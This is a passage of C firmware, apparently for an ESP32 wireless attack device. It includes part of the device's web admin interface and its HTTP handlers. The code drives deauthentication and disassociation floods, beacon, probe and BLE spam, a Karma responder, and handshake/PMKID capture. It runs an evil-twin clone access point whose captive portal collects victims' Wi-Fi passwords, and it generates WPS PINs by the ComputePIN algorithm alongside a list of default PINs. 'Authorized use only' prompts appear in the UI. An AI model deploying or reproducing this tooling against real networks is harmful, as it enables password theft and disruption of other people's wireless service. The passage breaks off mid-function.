"async function loadPins(){if(!needSel())return; try{const j=JSON.parse(await api('/api/wps_pins?bssid='+encodeURIComponent(sel.bssid))); let out='Target: '+j.bssid+'\\nComputePIN (Zhao): '+j.compute_pin+'\\n\\nDerived:\\n'+(j.derived_pins||[]).join('\\n')+'\\n\\nCommon/default PINs:\\n'+(j.common_pins||[]).join('\\n'); out+='\\n\\nNote: test on your own equipment with reaver/bully/pixiewps as appropriate.'; $('pins').textContent=out; $('pins').classList.remove('muted');}catch(e){$('pins').textContent='pin err '+e;}}"
"async function doKarmaStart(){const ch=v('kch')||1; const dur=v('kdur')||120; if(!confirm(`AUTHORIZED USE ONLY.\\n\\nStart Karma responder on ch ${ch} for ${dur}s?`)) return; await act(`/api/karma_start?ch=${encodeURIComponent(ch)}&dur=${encodeURIComponent(dur)}`,'POST','Karma start'); setTimeout(loadKarma,1500);}"
"async function loadKarma(){try{const j=JSON.parse(await api('/api/karma_status')); let out='Probed SSIDs: '+j.count+' | frames sent: '+j.sent+'\\n\\n'; out += (j.ssids&&j.ssids.length)?j.ssids.map((s,i)=>`${i+1}. ${s}`).join('\\n'):'(none yet)'; $('karma').textContent=out; $('karma').classList.remove('muted');}catch(e){$('karma').textContent='karma err '+e;}}"
"async function doCloneStart(){const ssid=v('cloneSsid')||(sel?(sel.ssid||''):''); const ch=v('cloneCh')||(sel?(sel.ch||1):1); if(!ssid){ui('Enter SSID or select a target','err'); return;} if(!confirm(`AUTHORIZED USE ONLY.\\n\\nStart clone AP/captive portal?\\nSSID: ${ssid}\\nChannel: ${ch}\\n\\nDevice AP will change. Reconnect to \"${ssid}\" and open http://192.168.4.1/admin for admin UI.`)) return; await act(`/api/clone_start?ssid=${encodeURIComponent(ssid)}&ch=${encodeURIComponent(ch)}`,'POST','Clone AP start'); setTimeout(loadClone,1000);}"
"async function loadClone(){try{const j=JSON.parse(await api('/api/clone_status')); let out='Running: '+j.running+'\\nSSID: '+(j.ssid||'-')+'\\nChannel: '+(j.channel||'-')+'\\nSubmissions: '+(j.submits||0)+'\\nLast IP: '+(j.last_ip||'-')+'\\nLast password: '+(j.last_pass||'-'); if(j.running) out += '\\n\\nAdmin URL: http://192.168.4.1/admin (after connecting to cloned SSID)'; $('cloneStatus').textContent=out; $('cloneStatus').classList.remove('muted');}catch(e){$('cloneStatus').textContent='clone status err '+e;}}"
"refresh(); loadFiles(); loadLog(); toggleActiveOpts(); loadClone(); setInterval(()=>{refresh(); loadLog(); loadClone(); if(currentTab==='ble'){loadBle(); loadGatt(); loadSpam();}},5000);"
"</script></body></html>";

static esp_err_t root_get(httpd_req_t *req) {
    if (clone_ap_is_running()) {
        httpd_resp_set_type(req, "text/html");
        return httpd_resp_send(req, PORTAL_HTML, HTTPD_RESP_USE_STRLEN);
    }
    httpd_resp_set_type(req, "text/html");
    return httpd_resp_send(req, INDEX_HTML, HTTPD_RESP_USE_STRLEN);
}
static esp_err_t admin_get(httpd_req_t *req) {
    httpd_resp_set_type(req, "text/html");
    return httpd_resp_send(req, INDEX_HTML, HTTPD_RESP_USE_STRLEN);
}
static esp_err_t portal_get(httpd_req_t *req) {
    httpd_resp_set_type(req, "text/html");
    return httpd_resp_send(req, PORTAL_HTML, HTTPD_RESP_USE_STRLEN);
}
static esp_err_t captive_redirect(httpd_req_t *req) {
    if (clone_ap_is_running()) {
        httpd_resp_set_status(req, "302 Found");
        httpd_resp_set_hdr(req, "Location", "http://192.168.4.1/");
        return httpd_resp_send(req, "redirect", HTTPD_RESP_USE_STRLEN);
    }
    return root_get(req);
}

static const char *method_name(int m){
    switch(m){case HTTP_GET:return "GET";case HTTP_POST:return "POST";case HTTP_PUT:return "PUT";case HTTP_DELETE:return "DELETE";default:return "?";}
}
static esp_err_t not_found_handler(httpd_req_t *req, httpd_err_code_t err)
{
    (void)err;
    if (clone_ap_is_running()) {
        /* Captive portal catch-all: redirect unknown paths to portal */
        httpd_resp_set_status(req, "302 Found");
        httpd_resp_set_hdr(req, "Location", "http://192.168.4.1/");
        return httpd_resp_send(req, "redirect", HTTPD_RESP_USE_STRLEN);
    }
    app_log("web: 404 %s %s", method_name(req->method), req->uri);
    char msg[128];
    snprintf(msg, sizeof(msg), "No handler for %.8s %.96s", method_name(req->method), req->uri);
    httpd_resp_send_err(req, HTTPD_404_NOT_FOUND, msg);
    return ESP_OK;
}

static esp_err_t status_get(httpd_req_t *req) {
    app_state_t *s = app_state_get();
    char b[18]="-"; if (s->has_target) bssid_to_str(s->target_bssid,b,sizeof(b));
    cJSON *r=cJSON_CreateObject();
    cJSON_AddStringToObject(r,"version",APP_VERSION);
    cJSON_AddNumberToObject(r,"mode",s->mode); cJSON_AddNumberToObject(r,"channel",s->channel);
    cJSON_AddBoolToObject(r,"scanning",s->scanning); cJSON_AddBoolToObject(r,"sniffing",s->sniffing);
    cJSON_AddBoolToObject(r,"capturing",s->capturing); cJSON_AddBoolToObject(r,"active",s->active);
    cJSON_AddStringToObject(r,"target",b); cJSON_AddStringToObject(r,"pcap_file",s->pcap_file);
    cJSON_AddNumberToObject(r,"pcap_packets",s->pcap_packets); cJSON_AddNumberToObject(r,"eapol",s->eapol_count); cJSON_AddNumberToObject(r,"pmkid",s->pmkid_count);
    cJSON_AddNumberToObject(r,"pcap_dropped",pcap_dropped()); cJSON_AddNumberToObject(r,"pcap_sink",(int)pcap_sink()); cJSON_AddBoolToObject(r,"pcap_failed",pcap_sink_failed());
    char *out=cJSON_PrintUnformatted(r); httpd_resp_set_type(req,"application/json"); httpd_resp_sendstr(req,out); free(out); cJSON_Delete(r); return ESP_OK;
}

static void url_decode(char *dst, const char *src, size_t dst_len){
    size_t di=0;
    for(size_t i=0; src[i] && di+1<dst_len; i++){
        if(src[i]=='%' && src[i+1] && src[i+2]){
            char hex[3]={src[i+1],src[i+2],0}; char *end=NULL; long v=strtol(hex,&end,16);
            if(end && *end==0){ dst[di++]=(char)v; i+=2; continue; }
        }
        if(src[i]=='+'){ dst[di++]=' '; continue; }
        dst[di++]=src[i];
    }
    dst[di]=0;
}
static int qget(httpd_req_t *req, const char *key, char *val, size_t vlen){
    char buf[256]; char tmp[128];
    if (httpd_req_get_url_query_str(req,buf,sizeof(buf))!=ESP_OK) return 0;
    if (httpd_query_key_value(buf,key,tmp,sizeof(tmp))!=ESP_OK) return 0;
    url_decode(val, tmp, vlen);
    return 1;
}

static esp_err_t scan_post(httpd_req_t *req){
    char v[8]="all"; qget(req,"ch",v,sizeof(v));
    if (!strcmp(v,"all") || !strcmp(v,"0")) { app_log("web: scan once all channels (safe for web UI)"); recon_scan_once(); }
    else if (!strcmp(v,"hop")) { app_log("web: scan hop start (may disrupt AP/control connection)"); recon_start(0); }
    else { int ch=atoi(v); app_log("web: scan start fixed ch=%d", ch); recon_start((uint8_t)ch); }
    return httpd_resp_sendstr(req,"ok");
}
static esp_err_t scan_stop_post(httpd_req_t *req){ app_log("web: scan stop"); recon_stop(); return httpd_resp_sendstr(req,"ok"); }
static esp_err_t scan_results_get(httpd_req_t *req){
    ap_info_t *list = calloc(MAX_AP_RESULTS, sizeof(ap_info_t));
    if (!list) return httpd_resp_send_err(req,500,"oom");
    size_t n=recon_get_results(list,MAX_AP_RESULTS);
    cJSON *arr=cJSON_CreateArray();
    for(size_t i=0;i<n;i++){ char b[18]; bssid_to_str(list[i].bssid,b,sizeof(b)); cJSON *o=cJSON_CreateObject(); cJSON_AddStringToObject(o,"bssid",b); cJSON_AddStringToObject(o,"ssid",list[i].ssid); cJSON_AddNumberToObject(o,"ch",list[i].channel); cJSON_AddNumberToObject(o,"rssi",list[i].rssi); cJSON_AddNumberToObject(o,"auth",list[i].auth); cJSON_AddNumberToObject(o,"seen",list[i].seen); cJSON_AddItemToArray(arr,o);} 
    free(list);
    char *out=cJSON_PrintUnformatted(arr); httpd_resp_set_type(req,"application/json"); httpd_resp_sendstr(req,out); free(out); cJSON_Delete(arr); return ESP_OK;
}

static esp_err_t select_post(httpd_req_t *req){
    char bssid[24]=""; qget(req,"bssid",bssid,sizeof(bssid));
    uint8_t b[6]; if(!str_to_bssid(bssid,b)) { app_log("web: select bad bssid '%s'", bssid); return httpd_resp_send_err(req,400,"bad bssid"); }
    ap_info_t *list = calloc(MAX_AP_RESULTS, sizeof(ap_info_t));
    if (!list) return httpd_resp_send_err(req,500,"oom");
    size_t n=recon_get_results(list,MAX_AP_RESULTS);
    for(size_t i=0;i<n;i++){
        if(memcmp(list[i].bssid,b,6)==0){
            app_state_t *s=app_state_get(); memcpy(s->target_bssid,b,6); s->has_target=true; s->channel=list[i].channel;
            char bs[18]; bssid_to_str(b,bs,sizeof(bs));
            app_log("web: selected target %s (%s) ch=%u", list[i].ssid[0]?list[i].ssid:"(hidden)", bs, list[i].channel);
            free(list); return httpd_resp_sendstr(req,"ok");
        }
    }
    free(list);
    app_state_t *s=app_state_get(); memcpy(s->target_bssid,b,6); s->has_target=true;
    char bs[18]; bssid_to_str(b,bs,sizeof(bs));
    app_log("web: selected manual target %s", bs);
    return httpd_resp_sendstr(req,"ok");
}

static esp_err_t sniff_post(httpd_req_t *req){ char ch[8]="1", f[8]="all", pcap[4]="0"; qget(req,"ch",ch,sizeof(ch)); qget(req,"filter",f,sizeof(f)); qget(req,"pcap",pcap,sizeof(pcap));
    sniff_filter_t fl=SNIFF_ALL; if(!strcmp(f,"mgmt"))fl=SNIFF_MGMT; else if(!strcmp(f,"data"))fl=SNIFF_DATA; else if(!strcmp(f,"eapol"))fl=SNIFF_EAPOL;
    app_log("web: sniff start ch=%s filter=%s pcap=%s", ch,f,pcap);
    esp_err_t err=sniffer_start(atoi(ch),fl,atoi(pcap)!=0);
    if(err!=ESP_OK) app_log("web: sniff start failed: %s", esp_err_to_name(err));
    return httpd_resp_sendstr(req, err==ESP_OK?"ok":"err"); }
static esp_err_t sniff_stop_post(httpd_req_t *req){ app_log("web: sniff stop"); sniffer_stop(); return httpd_resp_sendstr(req,"ok"); }

static esp_err_t capture_post(httpd_req_t *req){
    char bssid[24]="", ch[8]="0";
    qget(req,"bssid",bssid,sizeof(bssid));
    qget(req,"ch",ch,sizeof(ch));
    uint8_t b[6];
    bool have_bssid = str_to_bssid(bssid,b);
    if (!have_bssid) {
        app_state_t *st = app_state_get();
        if (st->has_target) { memcpy(b, st->target_bssid, 6); have_bssid = true; app_log("web: capture using selected target (param bssid='%s')", bssid); }
    }
    if (!have_bssid) { app_log("web: capture bad bssid '%s'", bssid); return httpd_resp_send_err(req,400,"bad bssid"); }
    int chi = atoi(ch);
    if (chi <= 0) {
        app_state_t *st = app_state_get();
        ap_info_t *list = calloc(MAX_AP_RESULTS, sizeof(ap_info_t));
        if (list) { size_t n=recon_get_results(list,MAX_AP_RESULTS); for(size_t i=0;i<n;i++){ if(memcmp(list[i].bssid,b,6)==0){ chi=list[i].channel; break; } } free(list); }
        if (chi<=0 && st->has_target && memcmp(st->target_bssid,b,6)==0) chi = st->channel;
        if (chi<=0) chi = 1;
    }
    char bs[18]; bssid_to_str(b,bs,sizeof(bs));
    app_log("web: capture start bssid=%s ch=%d", bs, chi);
    esp_err_t err=capture_start(b,(uint8_t)chi,true);
    if(err!=ESP_OK) app_log("web: capture start failed: %s", esp_err_to_name(err));
    return httpd_resp_sendstr(req, err==ESP_OK?"ok":"err");
}
static esp_err_t capture_smart_post(httpd_req_t *req){
    char bssid[24]="", ch[8]="0";
    qget(req,"bssid",bssid,sizeof(bssid));
    qget(req,"ch",ch,sizeof(ch));
    uint8_t b[6];
    bool have_bssid = str_to_bssid(bssid,b);
    if (!have_bssid) {
        app_state_t *st = app_state_get();
        if (st->has_target) { memcpy(b, st->target_bssid, 6); have_bssid = true; app_log("web: smart capture using selected target (param bssid='%s')", bssid); }
    }
    if (!have_bssid) { app_log("web: smart capture bad bssid '%s'", bssid); return httpd_resp_send_err(req,400,"bad bssid"); }
    int chi = atoi(ch);
    if (chi <= 0) {
        app_state_t *st = app_state_get();
        ap_info_t *list = calloc(MAX_AP_RESULTS, sizeof(ap_info_t));
        if (list) { size_t n=recon_get_results(list,MAX_AP_RESULTS); for(size_t i=0;i<n;i++){ if(memcmp(list[i].bssid,b,6)==0){ chi=list[i].channel; break; } } free(list); }
        if (chi<=0 && st->has_target && memcmp(st->target_bssid,b,6)==0) chi = st->channel;
        if (chi<=0) chi = 1;
    }
    char bs[18]; bssid_to_str(b,bs,sizeof(bs));
    app_log("web: smart capture start bssid=%s ch=%d", bs, chi);
    esp_err_t err=capture_start_smart(b,(uint8_t)chi);
    if(err!=ESP_OK) app_log("web: smart capture start failed: %s", esp_err_to_name(err));
    return httpd_resp_sendstr(req, err==ESP_OK?"ok":"err");
}

static esp_err_t capture_deauth_post(httpd_req_t *req){
    char bssid[24]="", ch[8]="0", dsec[8]="60", csec[8]="90", mode[16]="deauth", ssid[40]="";
    qget(req,"bssid",bssid,sizeof(bssid));
    qget(req,"ch",ch,sizeof(ch));
    qget(req,"deauth_sec",dsec,sizeof(dsec));
    qget(req,"stim_sec",dsec,sizeof(dsec));
    qget(req,"capture_sec",csec,sizeof(csec));
    qget(req,"mode",mode,sizeof(mode));
    qget(req,"ssid",ssid,sizeof(ssid));
    uint8_t b[6];
    bool have_bssid = str_to_bssid(bssid,b);
    if (!have_bssid) {
        app_state_t *st = app_state_get();
        if (st->has_target) { memcpy(b, st->target_bssid, 6); have_bssid = true; }
    }
    if (!have_bssid) { return httpd_resp_send_err(req,400,"bad bssid"); }
    int chi = atoi(ch);
    if (chi <= 0) {
        app_state_t *st = app_state_get();
        ap_info_t *list = calloc(MAX_AP_RESULTS, sizeof(ap_info_t));
        if (list) { size_t n=recon_get_results(list,MAX_AP_RESULTS); for(size_t i=0;i<n;i++){ if(memcmp(list[i].bssid,b,6)==0){ chi=list[i].channel; break; } } free(list); }
        if (chi<=0 && st->has_target && memcmp(st->target_bssid,b,6)==0) chi = st->channel;
        if (chi<=0) chi = 1;
    }
    int ds = atoi(dsec); if (ds<=0) ds=60;
    int cs = atoi(csec); if (cs<=0) cs=90;
    cap_stim_mode_t sm = CAP_STIM_DEAUTH;
    if (!strcmp(mode,"disassoc")) sm = CAP_STIM_DISASSOC;
    else if (!strcmp(mode,"beacon")) sm = CAP_STIM_BEACON;
    else if (!strcmp(mode,"probe")) sm = CAP_STIM_PROBE;
    else if (!strcmp(mode,"deauth")) sm = CAP_STIM_DEAUTH;
    char bs[18]; bssid_to_str(b,bs,sizeof(bs));
    app_log("web: stim-capture start mode=%s bssid=%s ch=%d stim=%ds capture=%ds ssid='%s'", mode, bs, chi, ds, cs, ssid);
    esp_err_t err=capture_start_stimulus_then_smart(sm, b,(uint8_t)chi, ssid[0]?ssid:NULL, ds, cs);
    if(err!=ESP_OK) app_log("web: stim-capture start failed: %s", esp_err_to_name(err));
    return httpd_resp_sendstr(req, err==ESP_OK?"ok":"err");
}

static esp_err_t capture_stop_post(httpd_req_t *req){ app_log("web: capture stop"); capture_stop(); return httpd_resp_sendstr(req,"ok"); }

static void wps_checksum_pin(uint32_t *pin)
{
    /* WPS PIN checksum: last digit is checksum of first 7 digits */
    uint32_t p = (*pin / 10) * 10;
    uint32_t acc = 0; uint32_t t = p / 10;
    int mul = 3;
    for (int i = 0; i < 7; i++) { acc += (t % 10) * mul; t /= 10; mul = (mul == 3) ? 1 : 3; }
    uint32_t c = (10 - (acc % 10)) % 10;
    *pin = p + c;
}

static uint32_t wps_pin_compute(const uint8_t bssid[6])
{
    /* Common ComputePIN (Zhao) algorithm used by many routers: uses last 3 bytes of BSSID */
    uint32_t pin = ((uint32_t)bssid[3] << 16) | ((uint32_t)bssid[4] << 8) | bssid[5];
    pin = pin % 10000000;
    wps_checksum_pin(&pin);
    return pin;
}

static esp_err_t wps_pins_get(httpd_req_t *req)
{
    char bssid[24] = "";
    qget(req, "bssid", bssid, sizeof(bssid));
    uint8_t b[6];
    if (!str_to_bssid(bssid, b)) {
        /* try selected target */
        app_state_t *st = app_state_get();
        if (!st->has_target) return httpd_resp_send_err(req, 400, "bad bssid");
        memcpy(b, st->target_bssid, 6);
        bssid_to_str(b, bssid, sizeof(bssid));
    }
    cJSON *o = cJSON_CreateObject();
    cJSON_AddStringToObject(o, "bssid", bssid);
    uint32_t compute = wps_pin_compute(b);
    char pinbuf[16];
    snprintf(pinbuf, sizeof(pinbuf), "%08u", (unsigned)compute);
    cJSON_AddStringToObject(o, "compute_pin", pinbuf);
    cJSON *arr = cJSON_CreateArray();
    /* common static/default WPS pins (for authorized testing) */
    const char *common[] = {"12345670","00000000","12345678","87654321","11223344","00000001","11111111","22222222","01234567","99999999",NULL};
    for (int i=0; common[i]; i++) cJSON_AddItemToArray(arr, cJSON_CreateString(common[i]));
    cJSON_AddItemToObject(o, "common_pins", arr);
    /* also include a few derived variants */
    cJSON *extra = cJSON_CreateArray();
    /* last 2 bytes based pin */
    uint32_t p2 = (((uint32_t)b[4] << 8) | b[5]) % 10000000; wps_checksum_pin(&p2);
    snprintf(pinbuf,sizeof(pinbuf),"%08u",(unsigned)p2); cJSON_AddItemToArray(extra, cJSON_CreateString(pinbuf));
    /* inverse */
    uint32_t p3 = (10000000 - (compute/10)) % 10000000; wps_checksum_pin(&p3);
    snprintf(pinbuf,sizeof(pinbuf),"%08u",(unsigned)p3); cJSON_AddItemToArray(extra, cJSON_CreateString(pinbuf));
    cJSON_AddItemToObject(o, "derived_pins", extra);
    char *out = cJSON_PrintUnformatted(o);
    httpd_resp_set_type(req, "application/json");
    httpd_resp_sendstr(req, out);
    free(out); cJSON_Delete(o);
    return ESP_OK;
}

static esp_err_t recon_clear_post(httpd_req_t *req)
{
    recon_clear();
    app_log("web: targets cleared");
    return httpd_resp_sendstr(req, "ok");
}

static esp_err_t active_post(httpd_req_t *req){
    char mode[16]="", ch[8]="1", bssid[24]="", dur[8]="10", ssid[40]="", rnd[8]="1";
    qget(req,"mode",mode,sizeof(mode)); qget(req,"ch",ch,sizeof(ch)); qget(req,"bssid",bssid,sizeof(bssid)); qget(req,"dur",dur,sizeof(dur));
    qget(req,"ssid",ssid,sizeof(ssid)); qget(req,"random",rnd,sizeof(rnd));
    active_cfg_t cfg; memset(&cfg,0,sizeof(cfg));
    if(!strcmp(mode,"deauth")) cfg.mode=ACT_DEAUTH; else if(!strcmp(mode,"disassoc")) cfg.mode=ACT_DISASSOC; else if(!strcmp(mode,"beacon")) cfg.mode=ACT_BEACON_SPAM; else if(!strcmp(mode,"probe")) cfg.mode=ACT_PROBE_SPAM; else { app_log("web: active bad mode '%s'", mode); return httpd_resp_send_err(req,400,"bad mode"); }
    cfg.channel = (uint8_t)atoi(ch);
    if (cfg.channel < 1 || cfg.channel > 14) cfg.channel = 1;
    cfg.duration_sec = atoi(dur);
    if (str_to_bssid(bssid,cfg.bssid)) cfg.has_bssid = true;
    strncpy(cfg.ssid, ssid, sizeof(cfg.ssid)-1);
    cfg.random_ssid = (!strcmp(rnd,"1") || !strcmp(rnd,"true") || !strcmp(rnd,"on"));
    if (ssid[0] && !qget(req,"random",rnd,sizeof(rnd))) cfg.random_ssid = false; /* custom ssid => fixed unless asked */
    /* for deauth/disassoc use selected target if no bssid */
    if ((cfg.mode==ACT_DEAUTH || cfg.mode==ACT_DISASSOC) && !cfg.has_bssid) {
        app_state_t *st = app_state_get();
        if (st->has_target) { memcpy(cfg.bssid, st->target_bssid, 6); cfg.has_bssid=true; if(cfg.channel==1 && st->channel) cfg.channel = st->channel; }
    }
    if ((cfg.mode==ACT_DEAUTH || cfg.mode==ACT_DISASSOC) && !cfg.has_bssid) { return httpd_resp_send_err(req,400,"target/bssid required"); }
    app_log("web: active start mode=%s ch=%u bssid=%s dur=%d ssid='%s'", mode,cfg.channel,bssid[0]?bssid:"(none)",cfg.duration_sec,cfg.ssid);
    esp_err_t err=active_start_cfg(&cfg);
    if(err!=ESP_OK) app_log("web: active start failed: %s", esp_err_to_name(err));
    return httpd_resp_sendstr(req, err==ESP_OK?"ok":"busy/err");
}
static esp_err_t active_stop_post(httpd_req_t *req){ app_log("web: active stop"); active_stop(); karma_stop(); return httpd_resp_sendstr(req,"ok"); }

static esp_err_t karma_start_post(httpd_req_t *req){
    char ch[8]="1", dur[8]="60";
    qget(req,"ch",ch,sizeof(ch)); qget(req,"dur",dur,sizeof(dur));
    int chi = atoi(ch); if (chi<=0||chi>14) chi=1;
    int d = atoi(dur); if (d<=0) d=60; if (d>600) d=600;
    app_log("web: karma start ch=%d dur=%d", chi, d);
    esp_err_t err = karma_start((uint8_t)chi, d);
    if (err!=ESP_OK) app_log("web: karma start failed: %s", esp_err_to_name(err));
    return httpd_resp_sendstr(req, err==ESP_OK?"ok":"err/busy");
}
static esp_err_t karma_stop_post(httpd_req_t *req){ app_log("web: karma stop"); karma_stop(); return httpd_resp_sendstr(req,"ok"); }
static esp_err_t karma_status_get(httpd_req_t *req){
    char ssids[20][33]; size_t n = karma_get_ssids(ssids, 20);
    cJSON *o=cJSON_CreateObject();
    cJSON_AddNumberToObject(o,"count",(int)n);
    cJSON_AddNumberToObject(o,"sent",(int)karma_sent());
    cJSON *arr=cJSON_CreateArray();
    for(size_t i=0;i<n;i++) cJSON_AddItemToArray(arr,cJSON_CreateString(ssids[i]));
    cJSON_AddItemToObject(o,"ssids",arr);
    char *out=cJSON_PrintUnformatted(o);
    httpd_resp_set_type(req,"application/json");
    httpd_resp_sendstr(req,out); free(out); cJSON_Delete(o); return ESP_OK;
}

static esp_err_t ble_scan_post(httpd_req_t *req){
    char dur[8]="8";
    qget(req,"dur",dur,sizeof(dur));
    int d = atoi(dur); if (d<=0) d=8; if (d>60) d=60;
    app_log("web: ble scan start dur=%d", d);
    esp_err_t err = ble_scan_start(d);
    if (err!=ESP_OK) { app_log("web: ble scan failed: %s", esp_err_to_name(err)); return httpd_resp_sendstr(req,"err"); }
    return httpd_resp_sendstr(req,"ok");
}
static esp_err_t ble_scan_stop_post(httpd_req_t *req){ app_log("web: ble scan stop"); ble_scan_stop(); return httpd_resp_sendstr(req,"ok"); }
static esp_err_t ble_clear_post(httpd_req_t *req){ ble_clear_results(); return httpd_resp_sendstr(req,"ok"); }
static esp_err_t ble_results_get(httpd_req_t *req){
    char namef[33]="", addrf[24]="", rssi_s[8]="-127";
    qget(req,"name",namef,sizeof(namef));
    qget(req,"addr",addrf,sizeof(addrf));
    qget(req,"rssi_min",rssi_s,sizeof(rssi_s));
    int rssi_min = atoi(rssi_s);
    ble_dev_t *list = calloc(60, sizeof(ble_dev_t));
    if(!list) return httpd_resp_send_err(req,500,"oom");
    size_t n = ble_get_results(list, 60, namef[0]?namef:NULL, addrf[0]?addrf:NULL, rssi_min);
    cJSON *o=cJSON_CreateObject();
    cJSON_AddBoolToObject(o,"scanning", ble_scan_is_running());
    cJSON_AddNumberToObject(o,"count", (int)n);
    cJSON *arr=cJSON_CreateArray();
    for(size_t i=0;i<n;i++){
        cJSON *it=cJSON_CreateObject();
        cJSON_AddStringToObject(it,"addr", list[i].addr);
        cJSON_AddStringToObject(it,"name", list[i].name);
        cJSON_AddNumberToObject(it,"rssi", list[i].rssi);
        cJSON_AddNumberToObject(it,"type", list[i].addr_type);
        cJSON_AddNumberToObject(it,"seen", (int)list[i].seen);
        cJSON_AddItemToArray(arr,it);
    }
    cJSON_AddItemToObject(o,"devices",arr);
    char *out=cJSON_PrintUnformatted(o);
    httpd_resp_set_type(req,"application/json");
    httpd_resp_sendstr(req,out);
    free(out); cJSON_Delete(o); free(list);
    return ESP_OK;
}
static esp_err_t ble_export_get(httpd_req_t *req){
    char fmt[8]="json", namef[33]="", addrf[24]="", rssi_s[8]="-127";
    qget(req,"fmt",fmt,sizeof(fmt));
    qget(req,"name",namef,sizeof(namef));
    qget(req,"addr",addrf,sizeof(addrf));
    qget(req,"rssi_min",rssi_s,sizeof(rssi_s));
    int rssi_min = atoi(rssi_s);
    ble_dev_t *list = calloc(60, sizeof(ble_dev_t));
    if(!list) return httpd_resp_send_err(req,500,"oom");
    size_t n = ble_get_results(list, 60, namef[0]?namef:NULL, addrf[0]?addrf:NULL, rssi_min);
    if (strcmp(fmt,"csv")==0) {
        httpd_resp_set_type(req,"text/csv");
        httpd_resp_set_hdr(req,"Content-Disposition","attachment; filename=ble_scan.csv");
        httpd_resp_sendstr_chunk(req,"name,addr,rssi,type,seen\n");
        char line[160];
        for(size_t i=0;i<n;i++){
            snprintf(line,sizeof(line),"\"%s\",%s,%d,%u,%u\n", list[i].name, list[i].addr, (int)list[i].rssi, (unsigned)list[i].addr_type, (unsigned)list[i].seen);
            httpd_resp_sendstr_chunk(req,line);
        }
        httpd_resp_sendstr_chunk(req,NULL);
    } else {
        cJSON *arr=cJSON_CreateArray();
        for(size_t i=0;i<n;i++){
            cJSON *it=cJSON_CreateObject();
            cJSON_AddStringToObject(it,"name",list[i].name);
            cJSON_AddStringToObject(it,"addr",list[i].addr);
            cJSON_AddNumberToObject(it,"rssi",list[i].rssi);
            cJSON_AddNumberToObject(it,"type",list[i].addr_type);
            cJSON_AddNumberToObject(it,"seen",(int)list[i].seen);
            cJSON_AddItemToArray(arr,it);
        }
        char *out=cJSON_PrintUnformatted(arr);
        httpd_resp_set_type(req,"application/json");
        httpd_resp_set_hdr(req,"Content-Disposition","attachment; filename=ble_scan.json");
        httpd_resp_sendstr(req,out);
        free(out); cJSON_Delete(arr);
    }
    free(list);
    return ESP_OK;
}
static esp_err_t ble_gatt_post(httpd_req_t *req){
    char addr[24]=""; char at[8]="0";
    if(!qget(req,"addr",addr,sizeof(addr))) return httpd_resp_send_err(req,400,"addr required");
    qget(req,"addr_type",at,sizeof(at));
    app_log("web: ble gatt browse %s type=%s", addr, at);
    esp_err_t err = ble_gatt_browse(addr, (uint8_t)atoi(at));
    if (err==ESP_ERR_INVALID_STATE) return httpd_resp_sendstr(req,"busy");
    if (err!=ESP_OK) { app_log("web: ble gatt failed: %s", esp_err_to_name(err)); return httpd_resp_sendstr(req,"err"); }
    return httpd_resp_sendstr(req,"started");
}
static esp_err_t ble_gatt_status_get(httpd_req_t *req){
    cJSON *o=cJSON_CreateObject();
    cJSON_AddBoolToObject(o,"busy", ble_gatt_is_busy());
    cJSON_AddBoolToObject(o,"connected", ble_gatt_is_connected());
    cJSON_AddStringToObject(o,"target", ble_gatt_target());
    cJSON_AddStringToObject(o,"result", ble_gatt_result());
    char *out=cJSON_PrintUnformatted(o);
    httpd_resp_set_type(req,"application/json");
    httpd_resp_sendstr(req,out); free(out); cJSON_Delete(o);
    return ESP_OK;
}
static esp_err_t ble_gatt_disconnect_post(httpd_req_t *req){ ble_gatt_disconnect(); return httpd_resp_sendstr(req,"ok"); }
static esp_err_t ble_spam_post(httpd_req_t *req){
    char mode[8]="4"; char dur[8]="10";
    qget(req,"mode",mode,sizeof(mode)); qget(req,"dur",dur,sizeof(dur));
    int m=atoi(mode); int d=atoi(dur);
    app_log("web: ble spam start mode=%d dur=%d", m, d);
    esp_err_t err = ble_spam_start(m,d);
    if (err!=ESP_OK) return httpd_resp_sendstr(req,"err");
    return httpd_resp_sendstr(req,"ok");
}
static esp_err_t ble_spam_stop_post(httpd_req_t *req){ ble_spam_stop(); return httpd_resp_sendstr(req,"ok"); }
static esp_err_t ble_spam_status_get(httpd_req_t *req){
    cJSON *o=cJSON_CreateObject();
    cJSON_AddBoolToObject(o,"running", ble_spam_is_running());
    cJSON_AddNumberToObject(o,"sent", ble_spam_sent());
    cJSON_AddStringToObject(o,"last", ble_spam_last_error());
    char *out=cJSON_PrintUnformatted(o);
    httpd_resp_set_type(req,"application/json"); httpd_resp_sendstr(req,out); free(out); cJSON_Delete(o); return ESP_OK;
}

static void url_decode_inplace(char *s){
    char tmp[256]; url_decode(tmp, s, sizeof(tmp)); strncpy(s, tmp, 255); s[255]=0;
}
static esp_err_t clone_start_post(httpd_req_t *req){
    char ssid[64]=""; char chs[8]="1";
    qget(req,"ssid",ssid,sizeof(ssid));
    qget(req,"ch",chs,sizeof(chs));
    if(!ssid[0]) {
        /* default to selected target ssid from recon results */
        app_state_t *st = app_state_get();
        if (st->has_target) {
            ap_info_t *aps = NULL; size_t n = 0;
            if (recon_get_results(&aps, &n) == ESP_OK && aps) {
                for (size_t i=0;i<n;i++) {
                    if (memcmp(aps[i].bssid, st->target_bssid, 6) == 0 && aps[i].ssid[0]) {
                        strncpy(ssid, aps[i].ssid, sizeof(ssid)-1);
                        break;
                    }
                }
            }
        }
    }
    if(!ssid[0]) return httpd_resp_send_err(req,400,"ssid required");
    int ch = atoi(chs); if(ch<1||ch>13) ch=1;
    app_log("web: clone AP start ssid='%s' ch=%d", ssid, ch);
    esp_err_t err = clone_ap_start(ssid, (uint8_t)ch);
    if(err!=ESP_OK) return httpd_resp_sendstr(req,"err");
    return httpd_resp_sendstr(req,"ok");
}
static esp_err_t clone_stop_post(httpd_req_t *req){
    app_log("web: clone AP stop");
    clone_ap_stop();
    return httpd_resp_sendstr(req,"ok");
}
static esp_err_t clone_status_get(httpd_req_t *req){
    clone_ap_status_t st; clone_ap_get_status(&st);
    cJSON *o=cJSON_CreateObject();
    cJSON_AddBoolToObject(o,"running", st.running);
    cJSON_AddStringToObject(o,"ssid", st.ssid);
    cJSON_AddNumberToObject(o,"channel", st.channel);
    cJSON_AddStringToObject(o,"last_ip", st.last_ip);
    cJSON_AddStringToObject(o,"last_pass", st.last_pass);
    cJSON_AddNumberToObject(o,"submits", st.submits);
    char *out=cJSON_PrintUnformatted(o);
    httpd_resp_set_type(req,"application/json"); httpd_resp_sendstr(req,out); free(out); cJSON_Delete(o); return ESP_OK;
}
static esp_err_t clone_submit_post(httpd_req_t *req){
    char buf[256] = {0};
    int total = req->content_len;
    if (total <= 0 || total >= (int)sizeof(buf)) total = (int)sizeof(buf)-1;
